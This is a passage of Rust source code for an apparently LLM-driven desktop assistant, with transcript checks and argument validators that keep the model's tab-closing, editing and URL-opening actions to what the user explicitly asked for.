            "2nd" | "#2" => {
                if !record_pick(FileOrdinalPick::Index(1)) {
                    return None;
                }
            }
            "third" | "3rd" | "#3" => {
                if !record_pick(FileOrdinalPick::Index(2)) {
                    return None;
                }
            }
            "fourth" | "4th" | "#4" => {
                if !record_pick(FileOrdinalPick::Index(3)) {
                    return None;
                }
            }
            "fifth" | "5th" | "#5" => {
                if !record_pick(FileOrdinalPick::Index(4)) {
                    return None;
                }
            }
            "sixth" | "6th" | "#6" | "seventh" | "7th" | "#7" | "eighth" | "8th" | "#8"
            | "ninth" | "9th" | "#9" | "tenth" | "10th" | "#10" => {
                return None;
            }
            other
                if other
                    .strip_prefix('#')
                    .and_then(|n| n.parse::<usize>().ok())
                    .is_some_and(|v| v == 0 || v > MAX_VISIBLE_FILE_RESULTS_CARD_ITEMS) =>
            {
                return None;
            }
            "last" => {
                if next.is_some_and(is_plural_quantifier) {
                    return None;
                }
                if next.is_some_and(|n| LAST_NON_ORDINAL_NEXT.contains(&strip_possessive(n))) {
                    i += 2;
                    continue;
                }
                let preceded_by_temporal = prev.is_some_and(|p| LAST_TEMPORAL_PREV.contains(&p))
                    || (prev == Some("the")
                        && prev2.is_some_and(|p2| LAST_TEMPORAL_PREV.contains(&p2)));
                if preceded_by_temporal {
                    i += 1;
                    continue;
                }
                if !record_pick(FileOrdinalPick::Last) {
                    return None;
                }
            }
            _ => {}
        }

        i += 1;
    }

    found
}

fn unwrap_untrusted_file_metadata_path(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    let unwrapped = trimmed
        .strip_prefix("<untrusted_file_metadata>")
        .and_then(|s| s.strip_suffix("</untrusted_file_metadata>"))
        .map(str::trim)
        .unwrap_or(trimmed);
    if unwrapped.is_empty() {
        None
    } else {
        Some(unwrapped.to_string())
    }
}

pub fn resolve_ordinal_pinned_path(transcript: &str, data: &Value) -> Option<String> {
    let pick = parse_explicit_file_ordinal_pick(transcript)?;
    let hits = data.get("hits").and_then(Value::as_array)?;
    let max_visible = data
        .get("shown_count")
        .and_then(Value::as_u64)
        .and_then(|n| usize::try_from(n).ok())
        .map(|n| n.min(MAX_VISIBLE_FILE_RESULTS_CARD_ITEMS))
        .unwrap_or(MAX_VISIBLE_FILE_RESULTS_CARD_ITEMS);
    let visible_hits = &hits[..hits.len().min(max_visible)];
    let hit = match pick {
        FileOrdinalPick::Index(idx) => visible_hits.get(idx),
        FileOrdinalPick::Last => visible_hits.last(),
    }?;
    if hit.get("is_dir").and_then(Value::as_bool) != Some(false) {
        return None;
    }
    if hit
        .get("snippet")
        .and_then(Value::as_str)
        .is_some_and(|s| !s.trim().is_empty())
    {
        return None;
    }
    hit.get("display_path")
        .and_then(Value::as_str)
        .and_then(unwrap_untrusted_file_metadata_path)
}

/// Returns `true` when `actual` matches the pinned `expected` path either verbatim or after
/// strictly expanding a leading `~/` against the real `$HOME` via [`crate::fs_safe::expand_tilde_path`].
pub(crate) fn pinned_file_paths_match(actual: &str, expected: &str) -> bool {
    let actual = actual.trim();
    let expected = expected.trim();
    if actual.is_empty() || expected.is_empty() {
        return false;
    }
    if actual == expected {
        return true;
    }
    if actual.starts_with("~//") || expected.starts_with("~//") {
        return false;
    }
    if actual.split('/').any(|seg| seg == "." || seg == "..")
        || expected.split('/').any(|seg| seg == "." || seg == "..")
    {
        return false;
    }
    expand_tilde_path(actual) == expand_tilde_path(expected)
}

fn normalize_pinned_tab_tokens(transcript: &str) -> Vec<String> {
    let normalized = transcript
        .replace(['\u{2018}', '\u{2019}', '\u{2032}', '\u{02BC}'], "'")
        .to_lowercase();
    normalized
        .split(|c: char| !c.is_alphanumeric() && c != '\'')
        .map(|tok| tok.trim_matches('\''))
        .filter(|tok| !tok.is_empty())
        .map(str::to_string)
        .collect()
}

/// Deterministic raw-transcript check gating `browser_tab_control(force_pinned=true)` so the LLM
/// cannot silently close a pinned tab without genuine user confirmation.
pub fn transcript_confirms_close_pinned_tab(transcript: &str) -> bool {
    let tokens = normalize_pinned_tab_tokens(transcript);
    if tokens.is_empty() {
        return false;
    }
    const NEGATIONS: &[&str] = &[
        "don't",
        "dont",
        "not",
        "never",
        "keep",
        "except",
        "leave",
        "no",
        "nope",
        "nah",
        "cancel",
        "canceled",
        "cancelled",
        "skip",
        "without",
        "save",
        "abort",
        "stop",
        "avoid",
        "preserve",
        "protect",
        "won't",
        "wont",
        "wouldn't",
        "wouldnt",
        "shouldn't",
        "shouldnt",
        "cannot",
        "can't",
        "cant",
    ];
    if tokens.iter().any(|t| NEGATIONS.contains(&t.as_str())) {
        return false;
    }
    tokens.iter().any(|t| {
        matches!(
            t.as_str(),
            "yes"
                | "yeah"
                | "yep"
                | "yup"
                | "sure"
                | "ok"
                | "okay"
                | "proceed"
                | "confirm"
                | "confirmed"
                | "anyway"
        )
    }) || tokens.windows(2).any(|w| {
        (w[0] == "go" && w[1] == "ahead")
            || (w[0] == "do" && w[1] == "it")
            || (w[0] == "close" && w[1] == "it")
    })
}

fn requests_tab_close(transcript: &str) -> bool {
    let tokens = normalize_pinned_tab_tokens(transcript);
    let mut words = tokens.as_slice();
    while let [first, rest @ ..] = words {
        if !matches!(
            first.as_str(),
            "hey"
                | "orca"
                | "arca"
                | "okay"
                | "ok"
                | "now"
                | "please"
                | "can"
                | "could"
                | "would"
                | "you"
                | "yes"
                | "yeah"
                | "just"
                | "go"
                | "ahead"
                | "and"
                | "lets"
                | "i"
                | "want"
                | "to"
        ) {
            break;
        }
        words = rest;
    }
    matches!(words, [verb, target @ ..] if matches!(verb.as_str(), "close" | "shut")
        && !target.is_empty()
        && !target.iter().any(|w| matches!(w.as_str(), "video" | "player" | "movie" | "window" | "app" | "unless" | "if" | "without")))
}

fn transcript_explicitly_names_closing_pinned_tab(transcript: &str) -> bool {
    let tokens = normalize_pinned_tab_tokens(transcript);
    let mentions_pinned = tokens.iter().any(|t| t == "pinned");
    let mentions_close_or_override = tokens.iter().any(|t| {
        matches!(
            t.as_str(),
            "close" | "closing" | "anyway" | "confirm" | "confirmed" | "force"
        )
    });
    mentions_pinned && mentions_close_or_override
}

/// Deterministic raw-transcript check determining whether a voice/text utterance explicitly
/// requests editing, fixing, building, or changing files/configuration (permitting
/// `delegate_task(mode="execute")`), vs. read-only analysis/investigation (`mode="plan"`).
pub fn transcript_has_explicit_edit_intent(transcript: &str) -> bool {
    let lower = transcript.to_ascii_lowercase();
    let normalized: String = lower
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '\'' || c == '-' {
                c
            } else {
                ' '
            }
        })
        .collect();
    let compact = normalized.split_whitespace().collect::<Vec<_>>().join(" ");

    const READ_ONLY_OVERRIDES: &[&str] = &[
        "read only",
        "read-only",
        "plan mode",
        "plan only",
        "only plan",
        "just plan",
        "just explain",
        "only explain",
        "no edits",
        "no changes",
        "no modifications",
        "don't edit",
        "do not edit",
        "don't change",
        "do not change",
        "don't modify",
        "do not modify",
        "don't touch",
        "do not touch",
        "without editing",
        "without changing",
        "without modifying",
        "dry run",
        "dry-run",
        "how would ",
        "how should ",
        "how could ",
        "how do i ",
        "how do we ",
        "how do you ",
        "how can i ",
        "how can we ",
        "how to ",
        "what would ",
        "should i ",
        "should we ",
        "why did ",
        "why does ",
        "why would ",
        "explain how ",
        "tell me how ",
        "describe how ",
        "show me how ",
        "walk me through ",
    ];
    if READ_ONLY_OVERRIDES.iter().any(|p| compact.contains(p)) {
        return false;
    }

    const NEGATION_PRECEDERS: &[&str] = &[
        "don't", "dont", "not", "never", "no", "without", "avoid", "stop",
    ];

    const EDIT_PHRASES: &[&str] = &[
        "set up",
        "clean up",
        "turn on",
        "turn off",
        "wire up",
        "hook up",
        "tear down",
        "roll back",
    ];

    let tokens: Vec<&str> = compact
        .split_whitespace()
        .map(|tok| tok.trim_matches(|c: char| !c.is_ascii_alphanumeric() && c != '\''))
        .filter(|tok| !tok.is_empty())
        .collect();

    let is_negated_at = |idx: usize| -> bool {
        if idx > 0 && NEGATION_PRECEDERS.contains(&tokens[idx - 1]) {
            return true;
        }
        if idx > 1 && tokens[idx - 2] == "do" && tokens[idx - 1] == "not" {
            return true;
        }
        false
    };

    for phrase in EDIT_PHRASES {
        let parts: Vec<&str> = phrase.split_whitespace().collect();
        if parts.len() == 2 {
            for idx in 0..tokens.len().saturating_sub(1) {
                if tokens[idx] == parts[0] && tokens[idx + 1] == parts[1] && !is_negated_at(idx) {
                    return true;
                }
            }
        }
    }

    const EDIT_WORDS: &[&str] = &[
        "fix",
        "repair",
        "patch",
        "edit",
        "modify",
        "change",
        "update",
        "refactor",
        "rewrite",
        "implement",
        "build",
        "create",
        "write",
        "add",
        "append",
        "insert",
        "remove",
        "delete",
        "uninstall",
        "install",
        "upgrade",
        "configure",
        "customize",
        "tweak",
        "enable",
        "disable",
        "switch",
        "rename",
        "apply",
        "commit",
        "deploy",
        "scaffold",
        "generate",
        "migrate",
        "setup",
        "rebind",
        "unbind",
        "format",
        "revert",
    ];

    const NOUN_PRECEDERS: &[&str] = &[
        "the", "a", "an", "this", "that", "these", "those", "my", "our", "your", "its", "last",
        "latest", "previous", "recent", "current", "new", "old", "failed", "failing", "broken",
    ];

    tokens.iter().enumerate().any(|(idx, tok)| {
        if !EDIT_WORDS.contains(tok) {
            return false;
        }
        if is_negated_at(idx) {
            return false;
        }
        if idx > 0 && NOUN_PRECEDERS.contains(&tokens[idx - 1]) {
            return false;
        }
        true
    })
}

// ============================================================================
// Pure Text, URL, App, and Argument Validators (Zero Subprocesses / Zero I/O)
// ============================================================================

/// Truncates a UTF-8 string cleanly on a character boundary at `max_bytes`.
pub fn cap_utf8_bytes(input: &str, max_bytes: usize) -> (String, bool) {
    if input.len() <= max_bytes {
        return (input.to_string(), false);
    }
    let mut end = max_bytes;
    while end > 0 && !input.is_char_boundary(end) {
        end -= 1;
    }
    (input[..end].to_string(), true)
}

/// Validates a Hyprland workspace number (`1..=100`, matching multi-monitor Omarchy workspaces).
pub fn validate_workspace(value: i64) -> Result<u8, String> {
    if (1..=100).contains(&value) {
        Ok(value as u8)
    } else {
        Err(format!("workspace must be between 1 and 100, got {value}"))
    }
}

/// Validates a Hyprland / Omarchy workspace ID (`1..=100`).
pub fn validate_hypr_workspace_id(value: i64) -> Result<u8, String> {
    validate_workspace(value)
}

/// Validates a requested application name or window class.
/// Rejects shell metacharacters, regex metacharacters, control chars, and leading dashes.
pub fn validate_app_name(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("app_name cannot be empty".to_string());
    }
    if trimmed.len() > 64 {
        return Err("app_name is too long (max 64 characters)".to_string());
    }
    if trimmed.starts_with('-') || trimmed.contains("..") {
        return Err(format!("invalid app_name '{trimmed}'"));
    }
    if !trimmed
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | '-' | '_' | '.'))
    {
        return Err(format!(
            "app_name contains disallowed characters: '{trimmed}'"
        ));
    }
    Ok(trimmed.to_string())
}

/// Resolves generic spoken app aliases (`"terminal"`, `"my terminal"`, `"browser"`,
/// `"files"`, `"file manager"`, `"editor"`) against the live list of open Hyprland app classes.
/// Returns `(resolved_target_for_focus, spoken_display_label)`.
pub fn resolve_focus_app_alias(requested: &str, open_apps: &[String]) -> (String, String) {
    let trimmed = requested.trim();
    let lower = trimmed.to_ascii_lowercase();
    let stripped = lower
        .strip_prefix("my ")
        .or_else(|| lower.strip_prefix("the "))
        .unwrap_or(&lower)
        .trim();

    let (candidates, fallback, label): (&[&str], &str, &str) = match stripped {
        "terminal" | "shell" | "console" => (
            &[
                "foot",
                "alacritty",
                "ghostty",
                "kitty",
                "wezterm",
                "org.omarchy.agent",
            ],
            "foot",
            "terminal",
        ),
        "browser" | "web browser" => (
            &[
                "chromium", "brave", "firefox", "chrome", "zen", "vivaldi", "arc",
            ],
            "chromium",
            "browser",
        ),
        "files" | "file manager" | "finder" | "nautilus" => (
            &[
                "org.gnome.nautilus",
                "nautilus",
                "flea",
                "thunar",
                "dolphin",
            ],
            "nautilus",
            "files",
        ),
        "editor" | "code editor" | "text editor" => (
            &["nvim", "neovim", "code", "cursor", "zed", "subl", "helix"],
            "nvim",
            "editor",
        ),
        _ => {
            let orig_stripped = if lower.starts_with("my ") && trimmed.len() >= 3 {
                trimmed[3..].trim()
            } else if lower.starts_with("the ") && trimmed.len() >= 4 {
                trimmed[4..].trim()
            } else {
                trimmed
            };
            let clean = if orig_stripped.is_empty() {
                trimmed
            } else {
                orig_stripped
            };
            return (clean.to_string(), clean.to_string());
        }
    };

    let target =
        match_open_app_candidate(open_apps, candidates).unwrap_or_else(|| fallback.to_string());
    (target, label.to_string())
}

/// Match an app ID, its final reverse-DNS component, or a known packaging
/// variant. "arc" in "archive" and "foot" in "barefoot" are not app IDs.
pub(crate) fn app_class_matches(class: &str, app: &str) -> bool {
    if class.is_empty() || app.is_empty() {
        return false;
    }
    if class.eq_ignore_ascii_case(app) {
        return true;
    }
    let leaf = class.rsplit('.').next().unwrap_or_default();
    if leaf.eq_ignore_ascii_case(app) {
        return true;
    }
    matches!(
        (
            leaf.to_ascii_lowercase().as_str(),
            app.to_ascii_lowercase().as_str()
        ),
        (
            "brave-origin" | "brave-browser" | "brave-browser-beta" | "brave-browser-nightly",
            "brave"
        ) | (
            "google-chrome"
                | "google-chrome-stable"
                | "google-chrome-beta"
                | "google-chrome-unstable",
            "chrome"
        ) | ("chromium-browser" | "ungoogled-chromium", "chromium")
            | (
                "firefox-esr" | "firefox-developer-edition" | "firefox-nightly",
                "firefox"
            )
            | ("vivaldi-stable" | "vivaldi-snapshot", "vivaldi")
            | ("code-oss" | "code-insiders" | "vscode", "code")
            | ("sublime_text" | "sublime-text", "subl")
    )
}

fn match_open_app_candidate(open_apps: &[String], candidates: &[&str]) -> Option<String> {
    for &cand in candidates {
        if let Some(exact) = open_apps
            .iter()
            .find(|app| app.eq_ignore_ascii_case(cand) && validate_app_name(app).is_ok())
        {
            return Some(exact.clone());
        }
        if let Some(matched) = open_apps
            .iter()
            .find(|app| app_class_matches(app, cand) && validate_app_name(app).is_ok())
        {
            return Some(matched.clone());
        }
    }
    None
}

/// Validates speaker volume delta (`"raise"`, `"lower"`, `"+N"`, `"-N"`, or `"N%"` for `0..=100`).
pub fn validate_volume_delta(raw: &str) -> Result<VolumeDelta, String> {
    let trimmed = raw.trim();
    if trimmed.eq_ignore_ascii_case("raise") {
        return Ok(VolumeDelta::Raise);
    }
    if trimmed.eq_ignore_ascii_case("lower") {
        return Ok(VolumeDelta::Lower);
    }

    if let Some(rest) = trimmed.strip_prefix('+') {
        let rest = rest.strip_suffix('%').unwrap_or(rest);
        let n = parse_u8_strict(rest, 0, 100)
            .ok_or_else(|| format!("invalid volume delta '{trimmed}'"))?;
        return Ok(VolumeDelta::RelativePlus(n));
    }
    if let Some(rest) = trimmed.strip_prefix('-') {
        let rest = rest.strip_suffix('%').unwrap_or(rest);
        let n = parse_u8_strict(rest, 0, 100)
            .ok_or_else(|| format!("invalid volume delta '{trimmed}'"))?;
        return Ok(VolumeDelta::RelativeMinus(n));
    }
    if let Some(rest) = trimmed.strip_suffix('%') {
        let n = parse_u8_strict(rest, 0, 100)
            .ok_or_else(|| format!("invalid volume percent '{trimmed}'"))?;
        return Ok(VolumeDelta::AbsolutePercent(n));
    }

    Err(format!(
        "invalid volume delta '{trimmed}': expected 'raise', 'lower', '+N', '-N', or 'N%'"
    ))
}

/// Validates optional speaker mute action (`"toggle"`, `"mute"`, or `"unmute"`).
pub fn validate_mute_action(raw: Option<&str>) -> Result<MuteAction, String> {
    match raw.map(str::trim) {
        None | Some("") | Some("toggle") => Ok(MuteAction::Toggle),
        Some("mute") => Ok(MuteAction::Mute),
        Some("unmute") => Ok(MuteAction::Unmute),
        Some(other) => Err(format!(
            "invalid mute action '{other}': expected 'toggle', 'mute', or 'unmute'"
        )),
    }
}

/// Validates display brightness value (`"+N%"`, `"N%-"`, or `"N%"`, normalizing `"-N%"` -> `"N%-"`).
pub fn validate_brightness_value(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if let Some(rest) = trimmed.strip_prefix('+').and_then(|s| s.strip_suffix('%')) {
        let n = parse_u8_strict(rest, 1, 100)
            .ok_or_else(|| format!("invalid brightness value '{trimmed}'"))?;
        return Ok(format!("+{n}%"));
    }
    if let Some(rest) = trimmed.strip_suffix("%-") {
        let n = parse_u8_strict(rest, 1, 100)
            .ok_or_else(|| format!("invalid brightness value '{trimmed}'"))?;
        return Ok(format!("{n}%-"));
    }
    if let Some(rest) = trimmed.strip_prefix('-').and_then(|s| s.strip_suffix('%')) {
        let n = parse_u8_strict(rest, 1, 100)
            .ok_or_else(|| format!("invalid brightness value '{trimmed}'"))?;
        return Ok(format!("{n}%-"));
    }
    if let Some(rest) = trimmed.strip_suffix('%') {
        let n = parse_u8_strict(rest, 0, 100)
            .ok_or_else(|| format!("invalid brightness value '{trimmed}'"))?;
        return Ok(format!("{n}%"));
    }

    Err(format!(
        "invalid brightness value '{trimmed}': expected '+N%', 'N%-', or 'N%'"
    ))
}

/// Validates an optional target MPRIS media player filter (e.g. `"spotify"`, `"vlc"`, `"brave"`).
pub fn validate_media_player(raw: Option<&str>) -> Result<Option<String>, String> {
    let Some(s) = raw.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(None);
    };
    if s.len() > 64 || s.starts_with('-') || s.chars().any(|c| c.is_control()) {
        return Err(format!("invalid media player name '{s}'"));
    }
    Ok(Some(s.to_string()))
}

/// Validates an MPRIS media playback action.
pub fn validate_media_action(raw: &str) -> Result<MediaAction, String> {
    match raw.trim() {
        "play_pause" => Ok(MediaAction::PlayPause),
        "play" => Ok(MediaAction::Play),
        "pause" => Ok(MediaAction::Pause),
        "next" => Ok(MediaAction::Next),
        "previous" => Ok(MediaAction::Previous),
        other => Err(format!(
            "invalid media action '{other}': expected 'play_pause', 'play', 'pause', 'next', or 'previous'"
        )),
    }
}

/// Validates optional `window_toggle_fullscreen` `mode` (`"fullscreen"`, `"maximized"`, or `"tiled"`).
pub fn validate_fullscreen_mode(raw: Option<&str>) -> Result<&'static str, String> {
    let trimmed = raw.map(str::trim).unwrap_or("");
    if trimmed.is_empty() {
        return Ok("fullscreen");
    }
    match trimmed.to_ascii_lowercase().as_str() {
        "fullscreen" | "full" | "real" => Ok("fullscreen"),
        "maximized" | "maximize" | "full_width" | "fullwidth" => Ok("maximized"),
        "tiled" | "fake" => Ok("tiled"),
        other => Err(format!(
            "unsupported fullscreen mode '{other}'; expected 'fullscreen', 'maximized', or 'tiled'"
        )),
    }
}

/// Validates optional `window_toggle_fullscreen` `action` (`"toggle"` default, `"set"`, or `"unset"`).
pub fn validate_fullscreen_action(raw: Option<&str>) -> Result<&'static str, String> {
    let trimmed = raw.map(str::trim).unwrap_or("");
    if trimmed.is_empty() {
        return Ok("toggle");
    }
    match trimmed.to_ascii_lowercase().as_str() {
        "toggle" => Ok("toggle"),
        "set" | "on" | "enter" | "enable" => Ok("set"),
        "unset" | "off" | "exit" | "leave" | "disable" => Ok("unset"),
        other => Err(format!(
            "unsupported fullscreen action '{other}'; expected 'toggle', 'set', or 'unset'"
        )),
    }
}

/// Validates `requested` theme name against the exact theme names returned by `omarchy theme list`.
/// Returns the canonical theme name from `available` (never returns raw user input).
pub fn validate_theme_name(requested: &str, available: &[String]) -> Result<String, String> {
    let trimmed = requested.trim();
    if trimmed.is_empty()
        || trimmed.len() > 64
        || trimmed.starts_with('-')
        || trimmed.contains('/')
        || trimmed.contains('\\')
        || trimmed.contains("..")
        || trimmed.chars().any(|c| c.is_control())
    {
        return Err(format!("invalid theme name '{trimmed}'"));
    }

    if let Some(found) = available.iter().find(|t| t.eq_ignore_ascii_case(trimmed)) {
        return Ok(found.clone());
    }

    let norm_req = normalize_theme_key(trimmed);
    if let Some(found) = available
        .iter()
        .find(|t| normalize_theme_key(t) == norm_req)
    {
        return Ok(found.clone());
    }

    Err(format!(
        "unknown theme '{trimmed}'. Available themes: {}",
        available.join(", ")
    ))
}

fn normalize_theme_key(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            '-' | '_' => ' ',
            other => other.to_ascii_lowercase(),
        })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// Validates reminder duration (`1..=1440` minutes) and message (safe text, <= 240 chars).
pub fn validate_reminder(minutes: i64, message: &str) -> Result<(u32, String), String> {
    if !(1..=1440).contains(&minutes) {
        return Err(format!(
            "reminder minutes must be between 1 and 1440, got {minutes}"
        ));
    }

    let trimmed = message.trim();
    if trimmed.len() > 240 {
        return Err("reminder message is too long (max 240 characters)".to_string());
    }
    if trimmed.chars().any(|c| c.is_control()) {
        return Err("reminder message contains disallowed control characters".to_string());
    }
    if trimmed.starts_with('-') {
        return Err("reminder message cannot start with '-'".to_string());
    }

    Ok((minutes as u32, trimmed.to_string()))
}

/// Validates screenshot mode (`"fullscreen"`, `"windows"`, or `"region"`).
pub fn validate_screenshot_mode(raw: &str) -> Result<&'static str, String> {
    match raw.trim() {
        "fullscreen" => Ok("fullscreen"),
        "windows" => Ok("windows"),
        "region" => Ok("region"),
        other => Err(format!(
            "invalid screenshot mode '{other}': expected 'fullscreen', 'windows', or 'region'"
        )),
    }
}

/// Validates an allowlisted application target for `launch_app` and returns the canonical
/// `(app_key, omarchy_argv)` pair.
pub fn validate_launch_app(raw: &str) -> Result<(&'static str, &'static [&'static str]), String> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "browser" => Ok(("browser", &["launch", "browser"])),
        "terminal" => Ok(("terminal", &["launch", "terminal"])),
        "files" => Ok(("files", &["launch", "nautilus"])),
        "spotify" => Ok(("spotify", &["launch", "spotify"])),
        "editor" => Ok(("editor", &["launch", "editor"])),
        other => Err(format!(
            "app '{other}' is not in the allowlist (browser, terminal, files, spotify, editor)"
        )),
    }
}

/// Strictly validates that `raw` is an `http://` or `https://` URL with a non-empty host.
pub fn is_allowed_http_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 2048 {
        return Err("URL must be non-empty and at most 2048 characters".to_string());
    }
    if trimmed.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return Err("URL contains disallowed whitespace or control characters".to_string());
    }
    let parsed = Url::parse(trimmed).map_err(|e| format!("invalid URL '{trimmed}': {e}"))?;
    match parsed.scheme() {
        "http" | "https" => {}
        other => {
            return Err(format!(
                "restricted URL scheme '{other}:'; only http:// and https:// are permitted"
            ));
        }
    }
    if parsed.host_str().map(str::is_empty).unwrap_or(true) {
        return Err(format!("URL '{trimmed}' is missing a host"));
    }
    Ok(parsed.as_str().to_string())
}

/// Validates a URL strictly as `http://` or `https://` via `url::Url` with a non-empty host.
pub fn validate_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 2048 {
        return Err("URL must be non-empty and at most 2048 characters".to_string());
    }
    if trimmed.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return Err("URL contains disallowed whitespace or control characters".to_string());
    }

    let parsed = Url::parse(trimmed).map_err(|e| format!("invalid URL '{trimmed}': {e}"))?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return Err(format!(
            "URL scheme '{}' is not allowed; only http:// and https:// are permitted",
            parsed.scheme()
        ));
    }
    if parsed.host_str().map(str::is_empty).unwrap_or(true) {
        return Err(format!("URL '{trimmed}' is missing a host"));
    }

    Ok(parsed.as_str().to_string())
}

/// Validates an LLM-initiated `open_url` / `browser_navigate` / `browser_act(start_url)` call
/// against the user's transcript, spoken brand-to-domain allowlist, and configured host allowlist.
pub fn validate_llm_open_url_host(
    raw_url: &str,
    user_transcript: &str,
    allowed_hosts: &[String],
) -> Result<String, String> {
    validate_llm_open_url_host_with_thread(raw_url, user_transcript, &[], allowed_hosts)
}

/// Thread-aware variant of [`validate_llm_open_url_host`] checking the current user transcript
/// AND prior **user-only** turns from the active `SessionService` thread plus configured `allowed_hosts`.
pub fn validate_llm_open_url_host_with_thread(
    raw_url: &str,
    user_transcript: &str,
    user_thread_transcripts: &[String],
    allowed_hosts: &[String],
) -> Result<String, String> {
    validate_llm_open_url_host_with_thread_and_approved(
        raw_url,
        user_transcript,
        user_thread_transcripts,
        allowed_hosts,
        &[],
    )
}

fn validate_llm_open_url_host_with_thread_and_approved(
    raw_url: &str,
    user_transcript: &str,
    user_thread_transcripts: &[String],
    allowed_hosts: &[String],
    approved_hosts: &[String],
) -> Result<String, String> {
    let validated = validate_url(raw_url)?;
    let parsed = Url::parse(&validated).map_err(|e| format!("invalid URL '{validated}': {e}"))?;

    if !parsed.username().is_empty() || parsed.password().is_some() {
        warn!(url = %validated, "Blocked LLM open_url containing embedded userinfo credentials");
        return Err(
            "Policy denied: LLM open_url URLs must not contain embedded username/password credentials."
                .to_string(),
        );
    }

    let host = parsed
        .host_str()
        .unwrap_or("")
        .trim()
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if host.is_empty() {
        return Err("URL is missing a host".to_string());
    }

    if host_matches_allowlist(&host, allowed_hosts)
        || host_matches_approved_hosts(&host, approved_hosts)
    {
        return Ok(validated);
    }

    let (registrable, sld_label) = extract_registrable_domain(&host);
    if transcript_mentions_domain(user_transcript, &host, &registrable, sld_label.as_deref())
        || transcript_mentions_brand_for_host(user_transcript, &host)
    {
        return Ok(validated);
    }

    for prior_user in user_thread_transcripts {
        if transcript_mentions_domain(prior_user, &host, &registrable, sld_label.as_deref())
            || transcript_mentions_brand_for_host(prior_user, &host)
        {
            return Ok(validated);
        }
    }

    warn!(
        host = %host,
        registrable = %registrable,
        "Blocked LLM open_url to unmentioned external host"
    );
    Err(format!(
        "Policy denied: cannot open URL on host '{host}' ('{registrable}') because it was not mentioned in the user's request and is not in gemini.allowed_url_hosts."
    ))
}

fn transcript_mentions_brand_for_host(transcript: &str, host: &str) -> bool {
    mentions_brand(transcript, host, true)
}

/// An explicit brand may resolve to one of its known homepage hosts. It
/// never grants every arbitrary subdomain or a similar name on another TLD.
pub(crate) fn named_homepage(transcript: &str, host: &str) -> bool {
    mentions_brand(transcript, host.strip_prefix("www.").unwrap_or(host), false)
}

fn mentions_brand(transcript: &str, host: &str, allow_subdomains: bool) -> bool {
    const BRAND_DOMAIN_MAP: &[(&[&str], &[&str])] = &[
        (
            &["youtube", "ютуб"],
            &["youtube.com", "youtu.be", "music.youtube.com"],
        ),
        (
            &["twitter", "tweet", "tweets", "x.com"],
            &["twitter.com", "x.com"],
        ),
        (&["spotify"], &["open.spotify.com", "spotify.com"]),
        (&["github"], &["github.com"]),
        (&["gmail"], &["mail.google.com"]),
        (
            &["google docs", "google drive"],
            &["docs.google.com", "drive.google.com"],
        ),
        (&["google flights"], &["flights.google.com", "google.com"]),
        (&["google maps"], &["maps.google.com", "google.com"]),
        (&["google"], &["google.com"]),
        (&["reddit"], &["reddit.com"]),
        (&["wikipedia", "wiki"], &["wikipedia.org"]),
        (&["linkedin"], &["linkedin.com"]),
        (&["amazon"], &["amazon.com", "amazon.in"]),
        (&["netflix"], &["netflix.com"]),
        (&["chatgpt"], &["chatgpt.com"]),
        (&["claude"], &["claude.ai"]),
        (&["hacker news", "hackernews"], &["news.ycombinator.com"]),
        (&["stack overflow", "stackoverflow"], &["stackoverflow.com"]),
        (&["indigo", "goindigo"], &["goindigo.in"]),
        (&["air india", "airindia"], &["airindia.com", "airindia.in"]),
        (
            &["skyscanner"],
            &["skyscanner.com", "skyscanner.co.in", "skyscanner.net"],
        ),
        (&["makemytrip", "make my trip"], &["makemytrip.com"]),
        (&["booking.com"], &["booking.com"]),
        (
            &["expedia"],
            &["expedia.com", "expedia.co.in", "expedia.co.uk"],
        ),
        (&["kayak"], &["kayak.com", "kayak.co.in", "kayak.co.uk"]),
        (&["airbnb"], &["airbnb.com", "airbnb.co.in"]),
        (&["uber"], &["uber.com", "m.uber.com"]),
        (&["swiggy"], &["swiggy.com"]),
        (&["zomato"], &["zomato.com"]),
    ];

    let lower = transcript.to_lowercase();
    let dot_normalized = lower.replace(" dot ", ".");
    let tokens: Vec<&str> = lower
        .split(|c: char| !c.is_alphanumeric() && c != '-')
        .filter(|t| !t.is_empty())
        .collect();

    for &(aliases, domains) in BRAND_DOMAIN_MAP {
        let host_matches = domains
            .iter()
            .any(|&d| host == d || (allow_subdomains && host.ends_with(&format!(".{d}"))));
        if !host_matches {
            continue;
        }
        for &alias in aliases {
            if alias.contains('.') {
                if contains_bounded_domain(&lower, alias)
                    || contains_bounded_domain(&dot_normalized, alias)
                {
                    return true;
                }
            } else if alias.contains(' ') {
                let phrase_parts: Vec<&str> = alias.split_whitespace().collect();
                if !phrase_parts.is_empty()
                    && tokens
                        .windows(phrase_parts.len())
                        .any(|w| w == phrase_parts.as_slice())
                {
                    return true;
                }
            } else if tokens.contains(&alias) {
                return true;
            }
        }
    }

    false
}

const MULTI_PART_SUFFIXES: &[&str] = &[
    "co.uk",
    "org.uk",
    "ac.uk",
    "gov.uk",
    "com.au",
    "net.au",
    "org.au",
    "co.jp",
    "ne.jp",
    "or.jp",
    "co.nz",
    "com.br",
    "com.cn",
    "co.in",
    "com.mx",
    "co.za",
    "co.kr",
    "com.sg",
    "com.tw",
    "com.hk",
    "co.il",
    "com.tr",
    "com.ar",
    "com.pl",
    "github.io",
    "gitlab.io",
    "pages.dev",
    "workers.dev",
    "vercel.app",
    "netlify.app",
    "herokuapp.com",
    "appspot.com",
    "web.app",
    "firebaseapp.com",
    "amazonaws.com",
    "googleapis.com",
];

/// Extracts `(registrable_domain, optional_primary_sld_label)` for a lowercased hostname.
pub fn extract_registrable_domain(host: &str) -> (String, Option<String>) {
